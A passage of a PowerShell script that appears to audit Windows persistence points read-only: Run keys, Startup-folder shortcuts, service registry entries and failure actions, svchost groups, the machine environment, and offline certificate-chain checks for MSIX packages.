    foreach ($d in @($s32, (Join-WinPath $Root 'System'), $Root) + @($PathText -csplit ';')) {
        $x = ([string]$d).Trim(' ', "`t").Trim('"').Trim(' ', "`t")
        if ($x.Length -eq 0) { continue }
        # A drive path or a network path can be placed (the second is never
        # opened, and is a gap); anything else cannot.
        if ($x -cnotmatch '^[A-Za-z]:[\\/]' -and $x -cnotmatch '^[\\/]{2}') {
            if (-not (Test-InList $x @($script:pathOdd.ToArray()))) { $script:pathOdd.Add($x) }
            continue
        }
        $x = Get-NormalWinPath $x
        if (-not (Test-InList $x @($dirs.ToArray()))) { $dirs.Add($x) }
    }
    return @($dirs.ToArray())
}

$probeLive = { param([string]$p) Get-ImageFacts $p }
$driveKindLive = { param([string]$l) Get-DriveKind $l }
$script:searchDirs = @(Get-SearchDirs)
# Folders on the search path this audit did not look inside, and the names it
# was looking for: a raised gap, because "nothing by that name was found" is
# then not the whole answer.
$script:pathSkipped = New-Object System.Collections.Generic.List[string]
$script:namesAsked = New-Object System.Collections.Generic.List[string]
# The same, for folders this STANDARD-USER token was refused ("access
# denied"): the token explains that, so it is a deferral, counted, and not a
# gap. An administrator's token that is refused has no such explanation.
$script:pathDeferred = New-Object System.Collections.Generic.List[string]
$script:tokenElevated = Get-TokenElevated $Elevated {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}
# A name without a folder. Every candidate goes through Get-FileFacts like
# any other path, so a PATH folder on a network drive is never opened.
$whichLive = {
    param([string]$n)
    if (-not (Test-InList $n @($script:namesAsked.ToArray()))) { $script:namesAsked.Add($n) }
    $seen = 0
    foreach ($d in $script:searchDirs) {
        $seen++
        if ($seen -gt $script:MaxPathDirs) {
            $rest = "(and $($script:searchDirs.Count - $script:MaxPathDirs) more PATH folders)"
            if (-not (Test-InList $rest @($script:pathSkipped.ToArray()))) { $script:pathSkipped.Add($rest) }
            break
        }
        $c = Join-WinPath $d $n
        $f = Get-FileFacts $c $probeLive $driveKindLive
        $st = [string]$f.State
        if ($st -ceq 'absent' -or $st -ceq 'dir') { continue }
        # A file by that name is there -- readable or not, or itself a link
        # (an app execution alias): that is what Windows would find.
        if (Test-InList $st @('signed', 'unsigned', 'unverified')) { return $c }
        if ($st -ceq 'reparse' -and (Test-Same (Get-AsciiFold ([string]$f.Link)) (Get-AsciiFold (Get-NormalWinPath $c)))) { return $c }
        # The folder itself could not be looked into.
        if ($st -ceq 'unread' -and [bool]$f.Denied -and -not $script:tokenElevated) {
            if (-not (Test-InList $d @($script:pathDeferred.ToArray()))) { $script:pathDeferred.Add($d) }
        } elseif (-not (Test-InList $d @($script:pathSkipped.ToArray()))) { $script:pathSkipped.Add($d) }
    }
    return ''
}
$sysRoot = [string]$env:SystemRoot
$sysDrive = [string]$env:SystemDrive
if ($sysDrive.Length -eq 0) { $sysDrive = $sysRoot.Substring(0, 2) }
$wrote = $true

# The "when:" line for a component key. The registry reader takes '/' in a
# key path for a separator and '.' or '..' for a step, so a key so named
# would have ANOTHER key's time printed beside it; and a 32-bit PowerShell
# is shown the Wow6432Node key under the native key's name. Neither is timed.
function Get-KeyWhen {
    param([string]$Root, [string]$KeyName, [string]$FilePath)
    $kp = ''
    $odd = ($KeyName.Length -eq 0 -or $KeyName.Contains('/') -or $KeyName.Contains('\') -or $KeyName -ceq '.' -or $KeyName -ceq '..' -or $KeyName -cmatch '[\x00-\x1F]')
    if (-not $odd -and -not $script:wow64) { $kp = $Root.TrimEnd('\') + '\' + $KeyName }
    return (Get-WhenLine -KeyPath $kp -FilePath $FilePath)
}

# The Run and RunOnce reader. PINNED: tools\lint_shared_copies.ps1 keeps it
# identical to persistence_eval's copy.
function Read-RunValues {
    param($Base, [string]$SubPath)
    $k = $null
    try {
        try { $k = $Base.OpenSubKey($SubPath, $false) }
        catch {
            $den = ($_.Exception -is [System.Security.SecurityException] -or $_.Exception -is [System.UnauthorizedAccessException] -or ($_.Exception.InnerException -is [System.Security.SecurityException]))
            return @{ State = $(if ($den) { 'denied' } else { 'unreadable' }); Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); Values = @() }
        }
        if ($null -eq $k) { return @{ State = 'nokey'; Error = ''; Values = @() } }
        $vals = New-Object System.Collections.ArrayList
        foreach ($n in @($k.GetValueNames())) {
            # Graded expanded (as Windows runs it), shown raw: for another
            # account %USERPROFILE% expanded here is the AUDITOR's path.
            $raw = $k.GetValue($n, $null, [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
            [void]$vals.Add(@{ Name = $(if ($n) { [string]$n } else { '(Default)' }); Value = [string]$k.GetValue($n); Raw = [string]$raw; Kind = [string]$k.GetValueKind($n) })
        }
        return @{ State = 'ok'; Error = ''; Values = @($vals.ToArray()) }
    } catch {
        return @{ State = 'unreadable'; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); Values = @() }
    } finally { if ($k) { $k.Close() } }
}

# The Startup readers (-Part Startup). Each opens only a plain file in a
# folder Get-FileFacts already found to be a plain local folder: an item that
# is itself a link (a symbolic link to a server) or a cloud placeholder is
# described from the folder's own listing and never opened.
# A shortcut through WScript.Shell (one object per folder), read-only: its
# stored target, arguments, working folder and icon; none is opened here.
function Read-ShortcutLink {
    param($Shell, [string]$Path)
    try {
        $l = $Shell.CreateShortcut($Path)
        return @{ Ok = $true; Target = [string]$l.TargetPath; Args = [string]$l.Arguments; WorkDir = [string]$l.WorkingDirectory; Icon = [string]$l.IconLocation; Why = '' }
    } catch {
        return @{ Ok = $false; Target = ''; Args = ''; WorkDir = ''; Icon = ''; Why = (Get-OneLine ([string]$_.Exception.Message)) }
    }
}
# An Internet shortcut is INI text: its address is the URL= line of its
# [InternetShortcut] section, read as text (at most 64 KB), never followed. A
# URL= in any other section is not what Windows opens.
function Read-UrlFile {
    param([string]$Path)
    $fs = $null
    try {
        $fs = [IO.File]::Open($Path, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
        $buf = New-Object byte[] 65536
        $got = $fs.Read($buf, 0, $buf.Length)
        # Windows reads a Unicode INI file too: UTF-16 or UTF-8 with a byte
        # order mark is decoded as such, anything else as the ANSI code page.
        $ms = New-Object IO.MemoryStream ($buf, 0, $got)
        $sr = New-Object IO.StreamReader ($ms, [Text.Encoding]::Default, $true)
        $text = ([string]$sr.ReadToEnd()).Replace([string][char]0xFEFF, '')
        $sr.Dispose()
        $inSection = $false
        foreach ($l in @($text -split "`r?`n")) {
            if ($l -match '^\s*\[(.*)\]\s*$') { $inSection = ([string]$Matches[1]).Trim() -eq 'InternetShortcut'; continue }
            if ($inSection -and $l -match '^\s*URL\s*=(.*)$') { return @{ Ok = $true; Url = ([string]$Matches[1]).Trim(' ', "`t"); Why = '' } }
        }
        return @{ Ok = $true; Url = ''; Why = '' }
    } catch { return @{ Ok = $false; Url = ''; Why = (Get-OneLine ([string]$_.Exception.Message)) } }
    finally { if ($fs) { $fs.Dispose() } }
}
# The files directly in one Startup folder (Windows starts nothing from a
# subfolder of it), each described for Get-StartupReport from the folder's
# own listing first. At most MaxEntries + 1 are read: the report names the
# rest as a gap, and anything that can write the folder cannot stall the
# audit by filling it.
function Read-StartupItems {
    param([string]$Folder)
    $out = @{ State = 'ok'; Error = ''; Items = @(); More = $false }
    $items = New-Object System.Collections.Generic.List[object]
    $sh = $null; $noCom = $false; $noComWhy = ''
    try {
        $di = New-Object IO.DirectoryInfo $Folder
        foreach ($fi in $di.EnumerateFiles()) {
            if ($items.Count -ge ($script:MaxEntries + 1)) { $out.More = $true; break }
            $nm = [string]$fi.Name; $fp = [string]$fi.FullName
            $at = [int]$fi.Attributes
            # ReparsePoint (0x400), Offline (0x1000), RecallOnOpen (0x40000),
            # RecallOnDataAccess (0x400000): a link or a cloud placeholder.
            if ($at -band 0x441400) { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = 'a link or a cloud placeholder, which this audit does not open'; Path = $fp; HiddenSystem = $false }); continue }
            $hs = (($at -band 0x2) -ne 0) -and (($at -band 0x4) -ne 0)
            $ext = ([string][IO.Path]::GetExtension($nm)).ToLowerInvariant()
            if ($ext -ceq '.lnk') {
                if ($null -eq $sh -and -not $noCom) {
                    try { $sh = New-Object -ComObject WScript.Shell }
                    catch { $noCom = $true; $noComWhy = ('WScript.Shell, the shortcut reader, is not available: ' + (Get-OneLine ([string]$_.Exception.Message))) }
                }
                # Without it each shortcut is named as not read; the folder's
                # other items are still graded (a hit and a gap are separate).
                if ($noCom) { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $noComWhy; Path = $fp; HiddenSystem = $hs }); continue }
                $r = Read-ShortcutLink $sh $fp
                if ($r.Ok) { $items.Add(@{ Name = $nm; Kind = 'lnk'; Target = $r.Target; Args = $r.Args; WorkDir = $r.WorkDir; Icon = $r.Icon; Path = $fp; HiddenSystem = $hs }) }
                else { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $r.Why; Path = $fp; HiddenSystem = $hs }) }
            } elseif ($ext -ceq '.url') {
                $r = Read-UrlFile $fp
                if ($r.Ok) { $items.Add(@{ Name = $nm; Kind = 'url'; Url = $r.Url; Path = $fp; HiddenSystem = $hs }) }
                else { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $r.Why; Path = $fp; HiddenSystem = $hs }) }
            } else { $items.Add(@{ Name = $nm; Kind = 'file'; Path = $fp; HiddenSystem = $hs }) }
        }
    }
    catch [System.UnauthorizedAccessException] { $out.State = 'denied'; $out.Error = Get-OneLine ([string]$_.Exception.Message); return $out }
    catch { $out.State = 'unreadable'; $out.Error = Get-OneLine ([string]$_.Exception.Message); return $out }
    finally { if ($sh) { [void][Runtime.InteropServices.Marshal]::ReleaseComObject($sh) } }
    $out.Items = @($items.ToArray())
    return $out
}
# The 64-bit PowerShell, run on this script's Startup part with the same
# arguments; it writes the same markers. Exits when it has; returns when there
# is no 64-bit PowerShell to hand over to (then this one grades them).
function Invoke-NativeStartupPart {
    param([string]$Script, [string[]]$Forward)
    $nativePs = Join-Path ([string]$env:windir) 'Sysnative\WindowsPowerShell\v1.0\powershell.exe'
    if (-not (Test-Path -LiteralPath $nativePs -PathType Leaf)) { return }
    '[INFO] Startup folders: this is a 32-bit PowerShell, which is shown shortcuts through the 32-bit shell; the 64-bit PowerShell grades them instead.'
    & $nativePs @(@('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', $Script) + @($Forward))
    exit 0
}
# Where Windows is told to keep a Startup folder (Explorer\User Shell
# Folders): the raw value, or '' when there is none or it could not be read.
function Read-ShellFolderValue {
    param($Base, [string]$Name)
    $k = $null
    try {
        $k = $Base.OpenSubKey('Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders', $false)
        if ($null -eq $k) { return '' }
        return [string]$k.GetValue($Name, '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
    } catch { return '' }
    finally { if ($k) { $k.Close() } }
}

# ---- services (-Part Service): the live readers --------------------------
# Every key under HKLM\SYSTEM\CurrentControlSet\Services, through the 64-bit
# view, as stored: Type, Start, the raw ImagePath with its kind, and the
# ServiceDll a service host loads (under Parameters first, then on the key
# itself -- measured: DoSvc keeps it on the key). A key this token may not
# open is 'denied' (a standard-user token can explain that) or 'unreadable';
# one that vanished between the listing and the open is skipped. No more
# keys are opened than any Windows holds; the rest is counted.
$script:MaxServiceKeys = 8192
function Read-ServiceValue {
    param($Key, [string]$Name)
    $has = $false
    foreach ($vn in @($Key.GetValueNames())) { if ([string]::Equals([string]$vn, $Name, [StringComparison]::OrdinalIgnoreCase)) { $has = $true } }
    if (-not $has) { return @{ Kind = ''; Text = ''; Num = -1 } }
    $kind = [string]$Key.GetValueKind($Name)
    if ($kind -ceq 'DWord') { return @{ Kind = $kind; Text = ''; Num = [int]$Key.GetValue($Name) } }
    if ($kind -ceq 'String' -or $kind -ceq 'ExpandString') { return @{ Kind = $kind; Text = [string]$Key.GetValue($Name, '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames); Num = -1 } }
    return @{ Kind = $kind; Text = ''; Num = -1 }
}
# A key named HKLM:\<path> or HKCU:\<path>, opened read-only through the
# 64-bit view (HKCU has no other).
function Open-ServiceKey {
    param([string]$Spec)
    $hive = [Microsoft.Win32.RegistryHive]::LocalMachine
    if ($Spec -cmatch '^HKCU:\\') { $hive = [Microsoft.Win32.RegistryHive]::CurrentUser }
    $rel = $Spec -creplace '^HK(LM|CU):\\', ''
    $view = if ([Environment]::Is64BitOperatingSystem) { [Microsoft.Win32.RegistryView]::Registry64 } else { [Microsoft.Win32.RegistryView]::Default }
    $base = [Microsoft.Win32.RegistryKey]::OpenBaseKey($hive, $view)
    try { return @{ Base = $base; Key = $base.OpenSubKey($rel, $false) } } catch { $base.Close(); throw }
}
# A service's failure actions (the FailureActions value): what the service
# manager does at each failure, as a list of action types (0 none, 1
# restart, 2 reboot, 3 run the failure command; 4 is on Windows' own Task
# Scheduler and is not in Microsoft's list). The value is a
# SERVICE_FAILURE_ACTIONS block: the action count at byte 12, the actions
# from byte 20, eight bytes each (type, delay). Measured 2026-12-21 on 221
# services, checked against sc.exe qfailure: the offset field at byte 16 is
# not always 20, and the actions are at 20 regardless. State: absent | ok |
# unread (not binary, too short, or a count that does not fit).
function Read-ServiceFailureActions {
    param($Key)
    $has = $false
    foreach ($vn in @($Key.GetValueNames())) { if ([string]::Equals([string]$vn, 'FailureActions', [StringComparison]::OrdinalIgnoreCase)) { $has = $true } }
    if (-not $has) { return @{ State = 'absent'; Types = @(); Why = '' } }
    $kind = [string]$Key.GetValueKind('FailureActions')
    if ($kind -cne 'Binary') { return @{ State = 'unread'; Types = @(); Why = "it is stored as $kind, not as binary" } }
    $b = $Key.GetValue('FailureActions')
    if (-not ($b -is [byte[]]) -or $b.Length -lt 20) { return @{ State = 'unread'; Types = @(); Why = 'it is shorter than the block Windows writes' } }
    $cnt = [BitConverter]::ToUInt32($b, 12)
    if ($cnt -gt 64 -or (20 + 8 * $cnt) -gt $b.Length) { return @{ State = 'unread'; Types = @(); Why = "it says it holds $cnt action(s), which do not fit in its $($b.Length) bytes" } }
    $types = New-Object System.Collections.Generic.List[object]
    # (As a wide number: a type of 0x80000000 or more does not fit an int,
    # and must reach the grader as the undocumented kind it is.)
    for ($i = 0; $i -lt $cnt; $i++) { $types.Add([long][BitConverter]::ToUInt32($b, 20 + 8 * $i)) }
    return @{ State = 'ok'; Types = @($types.ToArray()); Why = '' }
}
function Read-ServiceEntries {
    param([string]$Spec = 'HKLM:\SYSTEM\CurrentControlSet\Services')
    $out = @{ State = 'ok'; Error = ''; Entries = @(); More = 0 }
    $base = $null; $k = $null
    try {
        try {
            $ok = Open-ServiceKey $Spec
            $base = $ok.Base; $k = $ok.Key
        } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
        if ($null -eq $k) { $out.State = 'unreadable'; $out.Error = 'the Services key is not there'; return $out }
        $names = @()
        try { $names = @($k.GetSubKeyNames()) } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
        $ents = New-Object System.Collections.Generic.List[object]
        $opened = 0
        foreach ($n in $names) {
            if ($opened -ge $script:MaxServiceKeys) { $out.More = $names.Count - $opened; break }
            $opened++
            $sk = $null; $pk = $null
            try {
                $sk = $k.OpenSubKey($n, $false)
                if ($null -eq $sk) { continue }
                $ty = Read-ServiceValue $sk 'Type'
                $sa = Read-ServiceValue $sk 'Start'
                $im = Read-ServiceValue $sk 'ImagePath'
                $dl = @{ Kind = ''; Text = ''; Num = -1 }
                $pk = $sk.OpenSubKey('Parameters', $false)
                if ($null -ne $pk) { $dl = Read-ServiceValue $pk 'ServiceDll' }
                $dk2 = Read-ServiceValue $sk 'ServiceDll'
                $dllKey = ''; $dllKeyKind = ''
                if (([string]$dl.Kind).Length -eq 0) { $dl = $dk2 }
                elseif (([string]$dk2.Kind).Length -gt 0) { $dllKey = [string]$dk2.Text; $dllKeyKind = [string]$dk2.Kind }
                # (Each on its own: a value that cannot be read must never
                # cost the service its own line.)
                $fc = @{ Kind = ''; Text = ''; Num = -1 }
                try { $fc = Read-ServiceValue $sk 'FailureCommand' } catch { $fc = @{ Kind = 'Unreadable'; Text = ($_.Exception.GetType().Name + ': ' + (Get-OneLine $_.Exception.Message)); Num = -1 } }
                $fa = @{ State = 'unread'; Types = @(); Why = '' }
                try { $fa = Read-ServiceFailureActions $sk } catch { $fa = @{ State = 'unread'; Types = @(); Why = ($_.Exception.GetType().Name + ': ' + (Get-OneLine $_.Exception.Message)) } }
                $ents.Add(@{ Name = [string]$n; State = 'ok'; Error = ''; Type = [int]$ty.Num; TypeKind = [string]$ty.Kind; Start = [int]$sa.Num; Image = [string]$im.Text; ImageKind = [string]$im.Kind; Dll = [string]$dl.Text; DllKind = [string]$dl.Kind; DllKey = $dllKey; DllKeyKind = $dllKeyKind
                             FcText = [string]$fc.Text; FcKind = [string]$fc.Kind; FaState = [string]$fa.State; FaTypes = @($fa.Types); FaWhy = [string]$fa.Why })
            } catch {
                $st = 'unreadable'
                if ($_.Exception -is [System.Security.SecurityException] -or $_.Exception -is [System.UnauthorizedAccessException]) { $st = 'denied' }
                $ents.Add(@{ Name = [string]$n; State = $st; Error = ($_.Exception.GetType().Name + ': ' + (Get-OneLine $_.Exception.Message)); Type = -1; TypeKind = ''; Start = -1; Image = ''; ImageKind = ''; Dll = ''; DllKind = '' })
            } finally {
                if ($pk) { $pk.Close() }
                if ($sk) { $sk.Close() }
            }
        }
        $out.Entries = @($ents.ToArray())
        return $out
    } finally {
        if ($k) { try { $k.Close() } catch {} }
        if ($base) { try { $base.Close() } catch {} }
    }
}
# The svchost groups (HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\
# Svchost): each REG_MULTI_SZ value names a group and lists its services,
# A-Z folded. $null when the key could not be read.
function Read-SvchostGroups {
    param([string]$Spec = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost')
    $base = $null; $k = $null
    try {
        $ok = Open-ServiceKey $Spec
        $base = $ok.Base; $k = $ok.Key
        if ($null -eq $k) { return $null }
        $g = @{}
        foreach ($vn in @($k.GetValueNames())) {
            if ([string]$k.GetValueKind($vn) -cne 'MultiString') { continue }
            $g[(Get-AsciiFold ([string]$vn))] = @(foreach ($m in @($k.GetValue($vn))) { Get-AsciiFold ([string]$m) })
        }
        return $g
    } catch { return $null }
    finally {
        if ($k) { try { $k.Close() } catch {} }
        if ($base) { try { $base.Close() } catch {} }
    }
}
# The environment Windows' service manager fills %variables% in from: the
# machine's (Session Manager\Environment), plus what Windows sets for every
# process -- the Windows folder and its drive, Program Files and the common
# files folders, ProgramData and Public -- each read from where Windows keeps
# it, never from this process's environment, which a user's own variables
# override. Values are filled in from one another (Path=%SystemRoot%\...).
# Keys are names, A-Z folded.
function Read-MachineEnvironment {
    $env0 = @{}
    $winDir0 = ''
    try { $winDir0 = [string][Environment]::GetFolderPath('Windows') } catch { $winDir0 = '' }
    $from = @{}
    $conflicts = New-Object System.Collections.Generic.List[string]
    # Values that hide text after a NUL, each said once (two names can come
    # from one value: ProgramFilesDir is both programfiles and programw6432).
    $hidden = New-Object System.Collections.Generic.List[hashtable]
    $hiddenSeen = @{}
    $base = $null
    try {
        $view = if ([Environment]::Is64BitOperatingSystem) { [Microsoft.Win32.RegistryView]::Registry64 } else { [Microsoft.Win32.RegistryView]::Default }
        $base = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, $view)
        foreach ($spec in @(@('SYSTEM\CurrentControlSet\Control\Session Manager\Environment', $null),
                            @('SOFTWARE\Microsoft\Windows\CurrentVersion', @(@('ProgramFilesDir', 'programfiles'), @('ProgramFilesDir', 'programw6432'), @('ProgramFilesDir (x86)', 'programfiles(x86)'),
                                @('CommonFilesDir', 'commonprogramfiles'), @('CommonFilesDir', 'commonprogramw6432'), @('CommonFilesDir (x86)', 'commonprogramfiles(x86)'),
                                @('ProgramFilesDir (Arm)', 'programfiles(arm)'), @('CommonFilesDir (Arm)', 'commonprogramfiles(arm)'))),
                            @('SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList', @(@('ProgramData', 'programdata'), @('ProgramData', 'allusersprofile'), @('Public', 'public'))))) {
            $k = $null
            try {
                $k = $base.OpenSubKey([string]$spec[0], $false)
                if ($null -eq $k) { continue }
                if ($null -eq $spec[1]) {
                    foreach ($vn in @($k.GetValueNames())) {
                        $vk = [string]$k.GetValueKind($vn)
                        if ($vk -ceq 'String' -or $vk -ceq 'ExpandString') {
                            $vc = Split-AtNul ([string]$k.GetValue($vn, '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames))
                            $env0[(Get-AsciiFold ([string]$vn))] = [string]$vc.Head
                            if (([string]$vc.Hidden).Length -gt 0) { $hidden.Add(@{ Name = [string]$vn; Vars = @(Get-AsciiFold ([string]$vn)); Where = 'HKLM\' + [string]$spec[0]; Cut = $vc }) }
                        }
                    }
                } else {
                    foreach ($pair in $spec[1]) {
                        $v = $k.GetValue([string]$pair[0], $null, [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
                        # (An environment block holds a value only up to its first NUL.)
                        if ($null -ne $v) {
                            $vc = Split-AtNul ([string]$v)
                            $v = [string]$vc.Head
                            $hk = [string]$spec[0] + '|' + [string]$pair[0]
                            if (([string]$vc.Hidden).Length -gt 0) {
                                if ($hiddenSeen.ContainsKey($hk)) { $hiddenSeen[$hk].Vars += @([string]$pair[1]) }
                                else { $he = @{ Name = [string]$pair[0]; Vars = @([string]$pair[1]); Where = 'HKLM\' + [string]$spec[0]; Cut = $vc }; $hiddenSeen[$hk] = $he; $hidden.Add($he) }
                            }
                        }
                        if ($null -eq $v -or ([string]$v).Length -eq 0) { continue }
                        $nm = [string]$pair[1]
                        # Two sources for one name, saying different things:
                        # which one the service manager uses is not measured.
                        if ($env0.ContainsKey($nm) -and -not (Test-SameExpanded ([string]$env0[$nm]) ([string]$v) @{ systemdrive = $winDir0.Substring(0, [Math]::Min(2, $winDir0.Length)); systemroot = $winDir0; windir = $winDir0 })) { $conflicts.Add($nm) }
                        else { $env0[$nm] = [string]$v }
                    }
                }
            } catch { continue }
            finally { if ($k) { $k.Close() } }
        }
    } catch {}
    finally { if ($base) { try { $base.Close() } catch {} } }
    # The Windows folder from Windows itself (GetWindowsDirectory: the folder
    # it booted), never from the registry's SystemRoot value, which an
    # administrator can rewrite to send every "Windows folder" test elsewhere.
    # A registry value that disagrees is said.
    $winDir = ''
    try { $winDir = [string][Environment]::GetFolderPath('Windows') } catch { $winDir = '' }
    $regRoot = ''
    try {
        $k2 = $base2 = $null
        $view2 = if ([Environment]::Is64BitOperatingSystem) { [Microsoft.Win32.RegistryView]::Registry64 } else { [Microsoft.Win32.RegistryView]::Default }
        $base2 = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, $view2)
        $k2 = $base2.OpenSubKey('SOFTWARE\Microsoft\Windows NT\CurrentVersion', $false)
        if ($k2) {
            # (Read up to its first NUL too: an extra trailing NUL there is
            # not a second Windows folder, and text hidden after one is said.)
            $rc = Split-AtNul ([string]$k2.GetValue('SystemRoot', ''))
            $regRoot = [string]$rc.Head
            if (([string]$rc.Hidden).Length -gt 0) { $hidden.Add(@{ Name = 'SystemRoot'; Vars = @('systemroot'); Where = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion'; Cut = $rc }) }
        }
    } catch { $regRoot = '' }
    finally { if ($k2) { $k2.Close() }; if ($base2) { $base2.Close() } }
    if ($regRoot.Length -gt 0 -and $winDir.Length -gt 0 -and -not [string]::Equals($regRoot.TrimEnd('\'), $winDir.TrimEnd('\'), [StringComparison]::OrdinalIgnoreCase)) { $conflicts.Add('SystemRoot (the registry says ' + $regRoot + ', Windows booted from ' + $winDir + ')') }
    foreach ($nm in @('systemroot', 'windir')) {
        if ($env0.ContainsKey($nm) -and $winDir.Length -gt 0 -and -not (Test-SameExpanded ([string]$env0[$nm]) $winDir @{ systemroot = $winDir })) { $conflicts.Add($nm) }
    }
    if ($winDir.Length -ge 3) {
        $env0['systemroot'] = $winDir
        $env0['windir'] = $winDir
        $env0['systemdrive'] = $winDir.Substring(0, 2)
    }
    for ($round = 0; $round -lt 4; $round++) {
        foreach ($kk in @($env0.Keys)) { $env0[$kk] = [string](Expand-WithTable ([string]$env0[$kk]) $env0).Text }
    }
    # A name two sources disagree on is left out: a service that uses it is
    # then named ("a variable the machine does not define"), never graded
    # with a guess.
    $leftOut = @{}
    foreach ($c in @($conflicts.ToArray())) { $ck = ([string]$c -split ' ')[0].ToLowerInvariant(); if ($ck -ne 'systemroot' -and $ck -ne 'windir') { [void]$env0.Remove($ck); $leftOut[$ck] = $true } }
    # What each hidden value is used for, so its line says it truly.
    # (A value two variables are filled in from is 'conflict' only when
    # both were left out: otherwise one of them is still filled in with it.)
    foreach ($hv in $hidden) {
        $hv.Use = ''
        $vs = @($hv.Vars)
        if ((@($vs | Where-Object { Test-InList ([string]$_) @('systemroot', 'windir', 'systemdrive') }).Count -gt 0) -and $winDir.Length -ge 3) { $hv.Use = 'boot' }
        elseif ($vs.Count -gt 0 -and @($vs | Where-Object { -not $leftOut.ContainsKey([string]$_) }).Count -eq 0) { $hv.Use = 'conflict' }
    }
    return @{ Vars = $env0; Conflicts = @($conflicts.ToArray()); Hidden = @($hidden.ToArray()) }
}
# Does a package's own block map vouch for this file? AppxBlockMap.xml lists
# each file of the package with its size and the SHA-256 of every 64 KB
# block (Microsoft, "Package block map schema"); Windows checks a package's
# files against it. The package's signature says nothing about a file put in
# its folder afterwards, so a file is the package's only when every block
# matches. The XML is read with no DTD and no resolver: reading it must never
# reach the network. Paths are passed openable (Get-OpenPath).
# Returns match | nomatch | notlisted | unread | nosig (the block map is
# not the one the package's signature vouches for) | nochain (the signer's
# certificate does not chain, offline, to a root this machine trusts; why
# in $script:lastChainWhy).
# The certificate chain of an MSIX package's signature file, built by
# Windows' own chain engine and NEVER from the network. A PRIVATE engine,
# whose only trusted roots are Microsoft Root Certificate Authority 2010
# and 2011, pinned by thumbprint (measured on the runner 2026-12-21: every
# installed package chains to one of them) -- an administrator can add a
# root to the machine's store, and the attacker this check is for is one.
# Engine and call both: cached URLs only, no fetching of missing issuers
# (AIA), no download of the root list, no revocation check; and with an
# exclusive root store no root list is consulted at all. The signer must
# carry the code-signing usage.
# A certificate past its end is never accepted as such: when the signature
# carries an RFC 3161 timestamp, the timestamp is VERIFIED (its own
# signature; its signer chained to the same pinned roots with the
# time-stamping usage; its imprint the hash of the package signature) and
# the signer's chain is built as at the timestamp's time. An unsigned
# attribute is not covered by the signature, so its mere presence proves
# nothing.
# Returns @{ Ok; Status (the engine's error bits, hex); Root (subject of
# the certificate the chain ends at); RootThumb; Stamped (a verified
# timestamp); At (the time the chain was built as at); Why }.
# The pinned Microsoft roots, read from this machine's root store by
# thumbprint (a thumbprint is the hash of the whole certificate, so no other
# certificate can answer to it). None there: nothing is trusted.
function Get-PinnedRoots {
    $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2Collection
    $st = $null
    try {
        $st = New-Object System.Security.Cryptography.X509Certificates.X509Store('Root', 'LocalMachine')
        $st.Open([System.Security.Cryptography.X509Certificates.OpenFlags]::ReadOnly)
        foreach ($t in $script:MsRootThumbs) { foreach ($x in @($st.Certificates.Find([System.Security.Cryptography.X509Certificates.X509FindType]::FindByThumbprint, $t, $false))) { if ([string]::Equals([string]$x.Thumbprint, $t, [StringComparison]::OrdinalIgnoreCase)) { [void]$c.Add($x) } } }
    } catch {}
    finally { if ($st) { $st.Close() } }
    return ,$c
}
# The hash named by an imprint's algorithm, or $null for one not known here.
function Get-ImprintHasher {
    param([string]$Oid)
    if ($Oid -ceq '2.16.840.1.101.3.4.2.1') { return [System.Security.Cryptography.SHA256]::Create() }
    if ($Oid -ceq '2.16.840.1.101.3.4.2.2') { return [System.Security.Cryptography.SHA384]::Create() }
    if ($Oid -ceq '2.16.840.1.101.3.4.2.3') { return [System.Security.Cryptography.SHA512]::Create() }
    if ($Oid -ceq '1.3.14.3.2.26') { return [System.Security.Cryptography.SHA1]::Create() }
    return $null
}
function Test-PackageChain {
    param($Cms, [byte[]]$Raw)
    $out = @{ Ok = $false; Status = ''; Root = ''; RootThumb = ''; Stamped = $false; At = ''; Why = ''; TsWhy = '' }
    try {
        if (-not ('DzChain' -as [type])) { Add-Type -TypeDefinition $script:DzChainSource -ErrorAction Stop }
        $leaf = $Cms.SignerInfos[0].Certificate
        if ($null -eq $leaf) { $out.Why = 'the signature file names no signer certificate'; return $out }
        $roots = Get-PinnedRoots
        if ($roots.Count -eq 0) { $out.Why = "neither pinned Microsoft root is in this machine's root store"; return $out }
        # The timestamp, verified, or none.
        $at = [long]0; $tsWhy = 'the signature carries no RFC 3161 timestamp'
        foreach ($ua in @($Cms.SignerInfos[0].UnsignedAttributes)) {
            if ($ua.Oid.Value -cne '1.3.6.1.4.1.311.3.3.1') { continue }
            try {
                $tok = New-Object System.Security.Cryptography.Pkcs.SignedCms
                $tok.Decode($ua.Values[0].RawData)
                $tok.CheckSignature($true)
                $hashOid = ''; $hashed = $null; $gen = [long]0
                if (-not [DzChain]::TstInfo($tok.ContentInfo.Content, [ref]$hashOid, [ref]$hashed, [ref]$gen)) { $tsWhy = 'its timestamp is not one this check can read'; break }
                $sig = [DzChain]::SignerSignature($Raw)
